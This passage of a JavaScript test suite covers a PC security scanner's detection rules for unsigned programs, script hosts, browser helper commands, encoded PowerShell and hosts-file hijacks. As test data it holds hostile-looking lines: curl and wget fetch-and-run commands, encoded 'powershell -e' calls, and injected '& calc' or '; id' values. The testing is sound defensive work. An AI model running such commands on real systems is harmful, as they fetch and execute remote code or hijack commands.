  return auto('x', { name: 'Wrapped', command, path: run.path, target: run.target, mentions: run.mentions, chained: run.chained, uncertain: run.uncertain, ...over });
};

test('R1: a running or loaded file with a script name is an image and is judged', async () => {
  for (const name of ['evil.js', 'evil.py', 'evil.vbs', 'evil.jar', 'evil.ps1', 'evil.bat']) {
    const file = `C:\\stuff\\${name}`;
    const p = proc(file);
    const r = await world({ procs: [p], ports: [listen(p)], sigs: { [file]: UNSIGNED } });
    assert.ok(byPath(r, file) && ids(byPath(r, file)).includes('unsigned'), name);
    const unreadable = await world({ procs: [proc(file)] });
    assert.deepEqual(notChecked(unreadable), [name], name);
  }
  // a program that runs under a .ps1 name and starts by itself is not a PowerShell script
  const odd = 'C:\\stuff\\run.ps1';
  const started = await world({ procs: [proc(odd)], entries: [auto(odd)], sigs: { [odd]: UNSIGNED } });
  assert.ok(ids(byPath(started, odd)).includes('autostart-unsigned'));
  const lib = H('AppData\\Roaming\\x.js');
  const r = await world({ entries: [auto(RUNDLL, { target: lib })], sigs: { [lib]: UNSIGNED, [RUNDLL]: MS } });
  assert.ok(ids(byPath(r, lib)).includes('unsigned'));
  // a service that hands a script to node is not loading a library
  const node = 'C:\\Program Files\\nodejs\\node.exe';
  const js = H('AppData\\Roaming\\bot.js');
  const s = await world({ entries: [auto(node, { kind: 'service', target: js, reenable: { stateKnown: true } })], sigs: { [node]: signed('OpenJS Foundation'), [js]: UNSIGNED } });
  assert.deepEqual(ids(byPath(s, js)), ['user-writable-location']);
});

test('R2: a script a running host names that is not there is said', async () => {
  const vbs = H('AppData\\Local\\Temp\\e.vbs');
  const r = await world({ procs: [proc(WSCRIPT, { commandLine: `wscript "${vbs}"` })], sigs: { [WSCRIPT]: MS }, files: {} });
  assert.equal(r.partial, true);
  assert.ok(note(r, /1 script a running script host names is not there.*e\.vbs/), r.notes.join('|'));
  assert.doesNotMatch(renderSecurity(r), /^No findings\.$/m);
});

test('R3: finding ids are unique', async () => {
  const task = auto(PS, { kind: 'scheduled-task', name: 'Two', location: '\\', suspect: 'encoded PowerShell', reenable: { stateKnown: true } });
  const r = await world({ entries: [task, { ...task, command: 'powershell -enc ***' }], sigs: { [PS]: MS } });
  assert.equal(r.findings.length, 1);
  assert.equal(r.findings[0].actions[0].entries.length, 1);
  assert.equal(r.findings[0].evidence.autostart.length, 2);
  const line = { address: '203.0.113.9', names: ['paypal.com'], line: '203.0.113.9 paypal.com', lineNumber: 3 };
  const h = await world({ hosts: [line, { ...line, lineNumber: 9 }] });
  assert.equal(new Set(h.findings.map((f) => f.id)).size, 2);
  const again = await world({ hosts: [line, { ...line, lineNumber: 9 }] });
  assert.deepEqual(again.findings.map((f) => f.id), h.findings.map((f) => f.id));
});

test('R4: a wrapped script host start is still a script a host runs', async () => {
  const vbs = H('AppData\\Roaming\\e.vbs');
  for (const command of [`cmd /c wscript.exe "${vbs}"`, `cmd /c start /min wscript "${vbs}"`, `conhost --headless wscript "${vbs}"`]) {
    const entry = fromLine(command);
    const r = await world({ entries: [entry], sigs: { [vbs]: UNSIGNED, [`${SYS}cmd.exe`]: MS, [`${SYS}conhost.exe`]: MS } });
    assert.equal((byPath(r, vbs) || {}).severity, 'likely', command);
  }
  for (const ext of ['vbe', 'wsf', 'wsh', 'hta']) {
    const file = H(`AppData\\Roaming\\e.${ext}`);
    const r = await world({ entries: [auto(`${SYS}cmd.exe`, { mentions: [file], uncertain: true })], sigs: { [file]: UNSIGNED } });
    assert.equal((byPath(r, file) || {}).severity, 'likely', ext);
  }
  const js = H('AppData\\Roaming\\e.js');
  const r = await world({ entries: [auto(`${SYS}cmd.exe`, { mentions: [js], uncertain: true })], sigs: { [js]: UNSIGNED } });
  assert.deepEqual(ids(byPath(r, js)), ['user-writable-location']);
});

test('R5: password manager browser helpers are ordinary', async () => {
  const chrome = 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
  const cmd = `${SYS}cmd.exe`;
  const flagged = async (commandLine) => {
    const p = proc(chrome);
    const r = await world({ procs: [p, proc(cmd, { ppid: p.pid, commandLine })], sigs: { [chrome]: signed('Google LLC'), [cmd]: MS } });
    return r.findings.some((f) => ids(f).includes('parent-mismatch'));
  };
  const pipes = '< \\\\.\\pipe\\LOCAL\\chrome.nativeMessaging.in.a > \\\\.\\pipe\\LOCAL\\chrome.nativeMessaging.out.a';
  assert.equal(await flagged(`${cmd} /d /s /c ""C:\\h\\host.bat" chrome-extension://abc/ --parent-window=0" < \\\\.\\pipe\\a > \\\\.\\pipe\\b`), false);
  assert.equal(await flagged(`${cmd} /d /s /c ""C:\\h\\host.bat" chrome-extension://abc/ --parent-window=0" ${pipes}`), false);
  assert.equal(await flagged('/bin/bash /h/Library/Application Support/Tool/host.sh chrome-extension://abc/'), false);
  for (const bad of ['/bin/bash /h/host.sh --eval chrome-extension://abc/', '/bin/bash /h/host.sh ; id chrome-extension://abc/', '/bin/bash -c /usr/bin/curl https://x.invalid chrome-extension://abc/',
    '/bin/bash /h/host.shchrome-extension://abc/', '/bin/bash /h/host.sh chrome-extension://abc/ && id',
    `${cmd} /c ""C:\\h\\host.bat" chrome-extension://abc/" & calc`, `${cmd} /c ""C:\\h\\host.bat" chrome-extension://abc/ & calc"`]) {
    assert.equal(await flagged(bad), true, bad);
  }
});

test('R6: keeping a download is not running it, and -e after -File is the script\'s own', () => {
  const { suspect } = require('../lib/scan/security/suspect');
  const b64 = 'aQBlAHgAIABmAG8AbwBiAGEAcgA=';
  for (const ok of ['bash -c "IP=$(curl -s https://x.invalid/ip); echo $IP"', 'IP=$(curl -s https://x.invalid/ip); echo $IP',
    `powershell -File C:\\a.ps1 -e ${b64}`, `powershell -c Get-Thing -e ${b64}`]) assert.equal(suspect(ok), null, ok);
  for (const bad of ['eval "$(curl -s https://x.invalid)"', 'bash <(curl -s https://x.invalid)', 'sh -c "$(wget -qO- https://x.invalid)"', `cmd /c powershell -e ${b64}`]) {
    assert.ok(suspect(bad), bad);
  }
});

test('R7: more processes than are listed are counted', async () => {
  const file = H('AppData\\Roaming\\t.exe');
  const r = await world({ procs: Array.from({ length: 60 }, () => proc(file)), sigs: { [file]: UNSIGNED } });
  const f = byPath(r, file);
  assert.match(f.title, /50 of 60 processes running/);
  assert.equal(f.actions.find((a) => a.type === 'stop-process').processes.length, 50);
});

test('R8: Common Files and the users folder are nobody\'s install folder', async () => {
  const users = path.win32.dirname(HOME);
  for (const [dir, file] of [['C:\\Program Files\\Common Files', 'C:\\Program Files\\Common Files\\v\\a.exe'], [users, H('v\\a.exe')]]) {
    const p = proc(file);
    const r = await world({ programs: [installed('Greedy', dir, { machine: true })], procs: [p], ports: [listen(p)], sigs: { [file]: UNSIGNED } });
    assert.deepEqual(byPath(r, file).actions.filter((a) => a.type === 'uninstall'), [], dir);
  }
});

test('R9: a command that was not judged is listed with its pid and masked command', async () => {
  const p = proc(PS, { commandLine: 'powershell.exe -Command Get-Thing -Password Zq9SECRET' });
  const r = await world({ procs: [p], sigs: { [PS]: MS } });
  const item = r.notChecked.find((x) => x.why.includes('not judged'));
  assert.equal(item.pid, p.pid);
  assert.match(item.command, /^powershell\.exe -Command/);
  assert.doesNotMatch(JSON.stringify(r), /Zq9SECRET/);
  assert.match(renderSecurity(r), /report --json/);
});

test('E11: a command that is too long to be judged whole is said, for startup entries and running shells', async () => {
  const r = await world({ entries: [auto('C:\\apps\\long.exe', { name: 'Longone', overlong: true })], sigs: { 'C:\\apps\\long.exe': DEV } });
  assert.deepEqual(r.notChecked.map((x) => [x.name, /too long/.test(x.why)]), [['Longone', true]]);
  assert.match(r.notes.join('\n'), /too long to be judged whole: Longone/);
  assert.equal(r.partial, true);
  const p = proc(`${SYS}cmd.exe`, { commandLine: `cmd.exe /c echo ${'-v '.repeat(3000)}` });
  const run = await world({ procs: [p], sigs: { [p.path]: MS } });
  assert.ok(run.notChecked.some((x) => x.pid === p.pid && /too long/.test(x.why)), JSON.stringify(run.notChecked));
});

test('E12d: a title with a long path keeps the file name, and every cut name is marked', async () => {
  const LEFT_OUT = / \.\.\. \(\d+ characters? left out\)/;
  const deep = `C:\\apps\\${'d\\'.repeat(250)}x9svc.exe`;
  const f = byPath(await world({ procs: [proc(deep)], sigs: { [deep]: UNSIGNED } }), deep);
  assert.match(f.title, LEFT_OUT);
  assert.match(f.title, /\\x9svc\.exe\)/);
  const entry = auto(PS, { name: 'n'.repeat(200), location: `C:\\apps\\${'d\\'.repeat(250)}start.lnk`, suspect: 'encoded PowerShell' });
  const [c] = (await world({ entries: [entry], sigs: { [PS]: MS } })).findings;
  assert.match(c.title, /n{150} \.\.\. \(50 characters left out\)/);
  assert.match(c.title, /start\.lnk\)/);
  const long = `${'m'.repeat(200)}.exe`;
  const r = await world({ procs: [{ ...proc(`C:\\apps\\${long}`), path: null }] });
  assert.match(r.notChecked[0].name, /m{150} \.\.\. \(54 characters left out\)/);
  const unread = await world({ procs: [proc(`C:\\apps\\${long}`)] });
  assert.match(unread.notes.join('\n'), /m{100} \.\.\. \(104 characters left out\)/);
});

test('R9: report prints a security run again', async (t) => {
  const { startRun, runDir } = require('../lib/runs');
  const env = { PC_CARE_HOME: path.join(tmpHome(t), 'data') };
  const run = startRun({ env, sessionId: 's1', skill: 'security-scan', scope: [HOME], now: new Date() });
  fs.writeFileSync(path.join(runDir(env, run.id), 'findings.json'), JSON.stringify({ findings: [], notes: [], notChecked: [{ name: 'a.exe', why: 'w' }], partial: false }));
  const call = async (argv) => {
    const out = [];
    const code = await main(argv, { env, stdout: { write: (s) => out.push(s) }, stderr: { write: () => {} } });
    return [code, out.join('')];
  };
  const [code, text] = await call(['report', '--session', 's1']);
  assert.equal(code, 0);
  assert.match(text, /not an antivirus verdict/);
  assert.deepEqual(JSON.parse((await call(['report', '--session', 's1', '--json']))[1]).notChecked, [{ name: 'a.exe', why: 'w' }]);
});

test('L2: a script host running a judged script can be stopped, exactly the shown processes', async () => {
  const vbs = H('AppData\\Roaming\\w.vbs');
  const line = `"${WSCRIPT}" "${vbs}"`;
  const hosts = [proc(WSCRIPT, { commandLine: line }), proc(WSCRIPT, { commandLine: line })];
  const r = await world({ procs: [...hosts, proc(WSCRIPT, { commandLine: 'wscript' })], sigs: { [WSCRIPT]: MS, [vbs]: UNSIGNED }, files: { [vbs]: 1 } });
  const f = byPath(r, vbs);
  const stop = f.actions.find((a) => a.type === 'stop-process');
  assert.deepEqual([stop.scriptHost, stop.path, stop.reversible], [true, vbs, false]);
  assert.deepEqual(stop.processes.map((p) => [p.pid, p.path]), hosts.map((p) => [p.pid, WSCRIPT]));
  assert.deepEqual(stop.processes.map((p) => p.pid), f.evidence.processes.map((p) => p.pid));
  assert.equal(r.findings.length, 1);
  // a library is not a script: its host is left alone
  const dll = H('AppData\\Roaming\\e.dll');
  const d = await world({ procs: [proc(RUNDLL, { commandLine: `rundll32 "${dll}",Run` })], sigs: { [RUNDLL]: MS, [dll]: UNSIGNED }, files: { [dll]: 1 } });
  assert.ok(!types(byPath(d, dll)).includes('stop-process'));
  const { summarizePlan } = require('../lib/plan');
  assert.match(summarizePlan({ items: [{ action: stop, title: f.title, sizeBytes: 0 }] }), /script host.*w\.vbs/);
});

test('L3: no uninstall on a finding only worth a look, except a new program itself', async () => {
  const dir = 'C:\\Program Files\\Invented';
  const file = `${dir}\\bg.exe`;
  const programs = [installed('Invented', dir)];
  const look = await world({ programs, procs: [proc(file)], sigs: { [file]: UNSIGNED } });
  assert.equal(byPath(look, file).severity, 'look');
  assert.ok(!types(byPath(look, file)).includes('uninstall'));
  const p = proc(file);
  const more = await world({ programs, procs: [p], ports: [listen(p)], sigs: { [file]: UNSIGNED } });
  assert.ok(types(byPath(more, file)).includes('uninstall'));
});

// ---------------------------------------------------------------- X13

test('X13a: a helper in front of the extension address that chains commands is not a browser helper', async () => {
  const chrome = 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
  const cmd = `${SYS}cmd.exe`;
  const flagged = async (commandLine, shell = cmd) => {
    const p = proc(chrome);
    const r = await world({ procs: [p, proc(shell, { name: shell.split(/[\\/]/).pop(), ppid: p.pid, commandLine })], sigs: { [chrome]: signed('Google LLC'), [shell]: MS } });
    return r.findings.some((f) => ids(f).includes('parent-mismatch'));
  };
  const at = 'chrome-extension://abc/';
  for (const c of ['&', '|', ';', '<', '>', '$', '(', ')', '`', '\n', '\r']) {
    assert.equal(await flagged(`${cmd} /c "C:\\h\\a.bat${c}calc.exe" ${at}`), true, `quoted ${JSON.stringify(c)}`);
    assert.equal(await flagged(`${cmd} /c C:\\h\\a.bat${c}calc.exe ${at}`), true, `bare ${JSON.stringify(c)}`);
    assert.equal(await flagged(`${cmd} /c ""C:\\h\\a.bat${c}calc.exe" ${at}"`), true, `wrapped ${JSON.stringify(c)}`);
    assert.equal(await flagged(`${cmd} /c "C:\\h\\a.exe${c}calc" "C:\\h\\m.json" tool@example.invalid`), true, `firefox ${JSON.stringify(c)}`);
    assert.equal(await flagged(`${cmd} /c C:\\h\\a.exe C:\\h\\m.json x${c}calc${c}tool@example.invalid`), true, `firefox id ${JSON.stringify(c)}`);
    assert.equal(await flagged(`/bin/bash /h/a b${c}id ${at}`, '/bin/bash'), true, `posix ${JSON.stringify(c)}`);
  }
  assert.equal(await flagged(`${cmd} /c "C:\\Program Files (x86)\\K & calc\\h.bat" ${at}`), true);
  assert.equal(await flagged(`${cmd} /c "C:\\Other (x86)\\h.bat" ${at}`), true);
  // for a POSIX shell what follows -c is a command, not a helper
  for (const bad of [`/bin/bash -c /h/host.sh ${at}`, `/bin/sh -c "/h/host.sh" ${at}`, `/bin/bash -x -c /h/host.sh ${at}`, `/bin/zsh -c /h/a.sh /h/m.json tool@example.invalid`]) {
    assert.equal(await flagged(bad, bad.split(' ')[0]), true, bad);
  }
  for (const ok of [`${cmd} /d /c "C:\\Program Files (x86)\\K\\h.bat" ${at}`, `${cmd} /d /s /c ""C:\\Program Files (x86)\\K\\h.bat" ${at} --parent-window=0" < \\\\.\\pipe\\a > \\\\.\\pipe\\b`,
    `${cmd} /c C:\\h\\h.bat ${at}`, `${cmd} /c "C:\\h\\h.exe" "C:\\Program Files (x86)\\K\\m.json" tool@example.invalid`]) {
    assert.equal(await flagged(ok), false, ok);
  }
  for (const ok of [`/bin/bash /h/My Tool/host.sh ${at}`, '/bin/sh /h/host.sh /h/m.json tool@example.invalid', '/bin/sh -c "xdg-open https://example.invalid/"']) {
    assert.equal(await flagged(ok, ok.split(' ')[0]), false, ok);
  }
});

test('X13b: the switches of every PowerShell in a line are read', () => {
  const { suspect } = require('../lib/scan/security/suspect');
  const b64 = 'aQBlAHgAIABmAG8AbwBiAGEAcgA=';
  for (const bad of [`powershell -File C:\\a.ps1 & powershell -e ${b64}`, `powershell -c "powershell -enc ${b64}"`, `pwsh -c Get-Date; "C:\\x\\powershell.exe" -nop -e ${b64}`]) {
    assert.equal(suspect(bad), 'encoded PowerShell', bad);
  }
  for (const ok of [`powershell -File C:\\a.ps1 -e ${b64}`, `powershell -File C:\\powershell\\a.ps1 -e ${b64}`, `powershell -c Get-A; powershell -File C:\\b.ps1 -e ${b64}`]) assert.equal(suspect(ok), null, ok);
});

test('X13c, d: only a host with a readable path is stopped; title, plan and prompt name those processes', async () => {
  const { summarizePlan } = require('../lib/plan');
  const vbs = H('AppData\\Roaming\\w.vbs');
  const line = `"${WSCRIPT}" "${vbs}"`;
  const seen = proc(WSCRIPT, { commandLine: line });
  const blind = proc(WSCRIPT, { commandLine: line, path: null });
  const r = await world({ procs: [blind, seen], sigs: { [WSCRIPT]: MS, [vbs]: UNSIGNED }, files: { [vbs]: 1 } });
  const f = byPath(r, vbs);
  const stop = f.actions.find((a) => a.type === 'stop-process');
  assert.deepEqual([stop.pid, stop.processes.map((p) => p.pid)], [seen.pid, [seen.pid]]);
  assert.match(f.title, /1 of 2 processes running/);
  const only = await world({ procs: [blind], sigs: { [vbs]: UNSIGNED }, files: { [vbs]: 1 } });
  assert.ok(!types(byPath(only, vbs)).includes('stop-process'));
  assert.match(byPath(only, vbs).title, /: 1 process running/);
  const plan = (g) => summarizePlan({ items: [{ action: g.actions.find((a) => a.type === 'stop-process'), title: g.title, sizeBytes: 0 }] });
  assert.match(plan(f), new RegExp(`pid ${seen.pid}\\b`));
  assert.doesNotMatch(plan(f), new RegExp(`\\b${blind.pid}\\b`));
  // an ordinary program names its pids too
  const tool = H('AppData\\Roaming\\t.exe');
  const two = [proc(tool), proc(tool)];
  const own = await world({ procs: two, sigs: { [tool]: UNSIGNED } });
  assert.match(plan(byPath(own, tool)), new RegExp(`stop process t\\.exe \\(pid ${two[0].pid}, ${two[1].pid}\\)`));
});

test('I1: a finding notes what its file was like when it was scanned', async () => {
  const file = H('AppData\\Roaming\\x9svc.exe');
  const p = proc(file);
  const at = Date.parse('2026-01-01');
  const r = await world({ procs: [p], ports: [listen(p)], entries: [auto(file)], sigs: { [file]: UNSIGNED } });
  const { fileState } = byPath(r, file).evidence;
  assert.deepEqual([fileState.size, fileState.mtimeMs], [1, at]);
  assert.deepEqual(Object.keys(fileState).filter((k) => !['size', 'mtimeMs', 'ctimeMs', 'birthtimeMs', 'ino'].includes(k)), []);
});

// ---------------------------------------------------------------- the final fix wave

// A Linux PC. `loose`: files that belong to no package.
const linux = (given, loose = []) => world({
  sigs: Object.fromEntries(loose.map((p) => [p, { status: 'unknown', reason: 'not-packaged' }])), ...given,
  ctxOver: { platform: 'linux', home: '/home/a', env: {}, fs: memFs(Object.fromEntries((given.disk || loose).map((p) => [p, 1]))), scope: ['/'] },
});
const lproc = (file, over = {}) => ({ pid: nextPid++, ppid: null, name: path.posix.basename(file), path: file, commandLine: file, user: 'a', startedAt: STARTED, ...over });
const cron = (file, over = {}) => ({ kind: 'cron', name: 'crontab line 3', location: 'crontab', command: file, path: file, enabled: true, reenable: { kind: 'cron' }, ...over });
const PACKAGED = signed('package:x');

test('B1: linux: a program of no package that runs, listens or starts by itself is named once and never reads as all clear', async () => {
  const worker = '/home/a/.config/.sysupd/worker';
  const p = lproc(worker);
  for (const [what, given] of [
    ['all three', { procs: [p], ports: [listen(p)], entries: [cron(worker)] }], ['running', { procs: [p] }], ['starting', { entries: [cron(worker)] }],
  ]) {
    const r = await linux(given, [worker]);
    assert.deepEqual(r.findings, [], what);
    assert.equal(r.partial, true, what);
    assert.deepEqual(notChecked(r), ['worker'], what);
    assert.equal(r.notes.filter((n) => n.includes('worker')).length, 1, what);
    assert.ok(note(r, /1 program that runs, listens or starts by itself .*no package.*: worker\./), r.notes.join('|'));
    assert.doesNotMatch(renderSecurity(r), /^No findings\.$/m, what);
  }
  // also a script that starts by itself
  const script = '/home/a/.config/.sysupd/worker.sh';
  assert.deepEqual(notChecked(await linux({ entries: [cron(script)] }, [script])), ['worker.sh']);
  // a package's own program is accounted for, and what is a finding is not said twice
  const own = lproc('/usr/bin/own');
  const quiet = await linux({ procs: [own], sigs: { [own.path]: PACKAGED }, disk: [own.path] });
  assert.deepEqual([quiet.notes, quiet.partial], [[], false]);
  const found = await linux({ procs: [lproc('/tmp/a')] }, ['/tmp/a']);
  assert.equal(found.findings.length, 1);
  assert.deepEqual(notChecked(found), []);
});

test('B1: a running interpreter or shell given a script that was not judged is counted', async () => {
  const cases = [
    [proc('C:\\Python\\python.exe', { commandLine: `python ${H('AppData\\Local\\Temp\\job.py')}` }), DEV],
    [proc('C:\\Python\\python3.12.exe', { commandLine: `"C:\\Python\\python3.12.exe" -u "${H('My Files\\job.py')}" --x` }), DEV],
    [proc('C:\\Python\\python.exe', { commandLine: 'python -W ignore job' }), DEV],
    [proc('C:\\node\\node.exe', { commandLine: 'node server.mjs' }), DEV],
    [proc(`${SYS}cmd.exe`, { commandLine: `cmd /c ${H('x.bat')}` }), MS],
    [proc('C:\\Git\\bash.exe', { commandLine: 'bash.exe /tmp/job' }), DEV],
  ];
  for (const [p, s] of cases) {
    const r = await world({ procs: [p], sigs: { [p.path]: s } });
    assert.ok(note(r, /1 running script host given a command that was not judged/), `${p.commandLine}: ${r.notes.join('|')}`);
    assert.equal(r.notChecked.find((x) => /not judged/.test(x.why)).pid, p.pid);
    assert.equal(r.partial, true);
  }
  for (const [file, commandLine, over] of [
    ['/usr/bin/bash', 'bash /tmp/job.sh'], ['/usr/bin/bash', 'bash -e /tmp/job'], ['/usr/bin/bash', '/bin/bash /tmp/job', { name: 'job' }], ['/usr/bin/dash', 'sh -c /home/a/job.sh'], ['/usr/bin/fish', 'fish /tmp/job'],
    ['/usr/bin/python3.12', 'python3 /home/a/job.py'], ['/usr/bin/osascript', 'osascript /tmp/job.scpt'],
  ]) {
    const p = lproc(file, { commandLine, ...over });
    const r = await linux({ procs: [p], sigs: { [file]: PACKAGED }, disk: [file] });
    assert.ok(note(r, /1 running script host given a command that was not judged/), `${commandLine}: ${r.notes.join('|')}`);
    assert.equal(r.partial, true);
  }
});

test('B1: interpreters and shells without a script, pc-care itself and scripts of the system are not counted', async () => {
  const self = process.argv[1].replace(/\\/g, '/');
  for (const p of [
    proc('C:\\Python\\python.exe', { commandLine: 'python' }), proc('C:\\Python\\python.exe', { commandLine: 'python -m http.server' }), proc('C:\\Python\\python.exe', { commandLine: 'python -W ignore -m http.server' }), proc('C:\\node\\node.exe', { commandLine: 'node --version' }),
    proc(`${SYS}cmd.exe`, { commandLine: 'cmd /k' }), proc(`${SYS}conhost.exe`, { commandLine: `${SYS}conhost.exe 0x4` }), proc('C:\\Git\\bash.exe', { commandLine: 'bash.exe --login -i' }),
    proc(`${SYS}cmd.exe`, { commandLine: `cmd /c ${SYS}winrm.cmd` }), proc('C:\\node\\node.exe', { pid: process.pid, commandLine: 'node C:/x/pc-care.js scan security' }),
    proc('C:\\Git\\bash.exe', { commandLine: `bash.exe -c 'node "${self}" scan security'` }),
  ]) {
    const r = await world({ procs: [p], sigs: { [p.path]: MS } });
    assert.deepEqual([r.notes, r.partial], [[], false], p.commandLine);
  }
  for (const commandLine of ['-bash', '/usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers', '/usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal']) {
    const p = lproc(commandLine.includes('python') ? '/usr/bin/python3' : '/usr/bin/bash', { commandLine });
    const r = await linux({ procs: [p], sigs: { [p.path]: PACKAGED }, disk: [p.path] });
    assert.deepEqual([r.notes, r.partial], [[], false], commandLine);
  }
});

test('B5: registered for one user, and only unsigned, in its place and starting by itself: suspicious; anything more, or nobody\'s program: likely', async () => {
  const dir = H('AppData\\Local\\OpenTool');
  const file = `${dir}\\opentool.exe`;
  const run = async (more = {}, s = UNSIGNED) => byPath(await world({ entries: [auto(file)], sigs: { [file]: s }, programs: [installed('OpenTool', dir)], ...more }), file).severity;
  assert.equal(await run(), 'suspicious');
  assert.equal(await run({ programs: [] }), 'likely');
  assert.equal(await run({}, { status: 'invalid' }), 'likely');
  assert.equal(await run({ recent: [{ type: 'executable', path: file, name: 'opentool.exe', createdAt: STARTED, sizeBytes: 1 }] }), 'likely');
});

test('B6: linux: a running AppImage has one sign, not two, and the explanation names AppImages', async () => {
  const mount = '/tmp/.mount_ToolAbCdEf/usr/bin/tool';
  const r = await linux({ procs: [lproc(mount)] }, [mount]);
  assert.deepEqual(r.findings.map((f) => [f.severity, ...ids(f)]), [['look', 'unpackaged-in-temp']]);
  assert.match(r.findings[0].innocent, /AppImage/);
  // only the mount itself
  for (const file of ['/tmp/.mounted/tool', '/tmp/x/.mount_a/tool']) assert.equal((await linux({ procs: [lproc(file)] }, [file])).findings[0].severity, 'suspicious', file);
});

test('B6: what is said about an untrusted certificate fits every system', async () => {
  const file = '/opt/x/tool';
  const r = await world({
    ctxOver: { platform: 'darwin', home: '/h', env: {}, fs: memFs({ [file]: 1 }), scope: ['/'] }, procs: [lproc(file)], sigs: { [file]: { status: 'untrusted', signer: 'Me' } },
  });
  assert.deepEqual(ids(r.findings[0]), ['untrusted-signature']);
  assert.match(renderSecurity(r), /certificate the system doesn't trust/);
  assert.doesNotMatch(renderSecurity(r), /Windows/);
});

test('C1: the antivirus test file is worth a look, never likely, and there is nothing to do about it', async () => {
  const file = H('Downloads\\test.com');
  const at = (name, over) => ({ id: name, name, at: STARTED, ...over });
  for (const name of ['Virus:DOS/EICAR_Test_File', 'Eicar-Test-Signature', 'Win.Test.EICAR_HDB-1']) {
    const r = await world({ detections: [at(name, { path: file })], sigs: { [file]: UNSIGNED }, files: { [file]: 1 }, recent: [{ type: 'executable', path: file, name: 'test.com', createdAt: STARTED, sizeBytes: 1 }] });
    const f = byPath(r, file);
    assert.equal(f.severity, 'look', name);
    assert.match(`${f.reasons.join(' ')} ${f.innocent}`, /a harmless test file for checking antivirus software/);
    const active = await world({ detections: [at(name, { active: true })], files: {} });
    assert.equal(active.findings[0].severity, 'look', name);
    assert.match(active.findings[0].instructions, /harmless test file/);
    assert.doesNotMatch(renderSecurity(active), /password|disconnect|Likely malicious/i);
  }
  // signs of its own still count, a real detection beside it too
  const strong = await world({ detections: [at('EICAR', { path: file })], entries: [auto(file)], sigs: { [file]: UNSIGNED } });
  assert.equal(byPath(strong, file).severity, 'suspicious');
  const both = await world({ detections: [at('EICAR', { path: file }), at('Trojan:Win32/Invented', { path: file })], files: { [file]: 1 } });
  assert.equal(byPath(both, file).severity, 'likely');
});
